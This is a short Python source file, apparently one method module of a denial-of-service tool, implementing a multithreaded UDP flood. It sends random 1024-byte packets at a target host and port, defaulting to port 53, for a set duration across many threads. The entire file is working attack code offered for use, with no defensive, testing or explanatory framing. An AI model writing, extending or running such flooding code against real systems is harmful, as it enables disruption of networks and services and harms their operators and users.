# methods/udp_flood.py
import random
import socket
import threading
import time


def _worker(host, port, duration, stats):
    end = time.time() + duration
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    try:
        while time.time() < end:
            s.sendto(random._urandom(1024), (host, port))
            stats.hit(ok=True)
    except Exception:
        stats.hit(ok=False)
    finally:
        s.close()


def udp_flood(target, port, duration, connections, stats):
    host = target
    port = int(port) if port else 53

    threads = [
        threading.Thread(
            target=_worker,
            args=(host, port, duration, stats),
            daemon=True,
        )
        for _ in range(connections)
    ]

    for t in threads:
        t.start()

    for t in threads:
        t.join(timeout=duration + 5)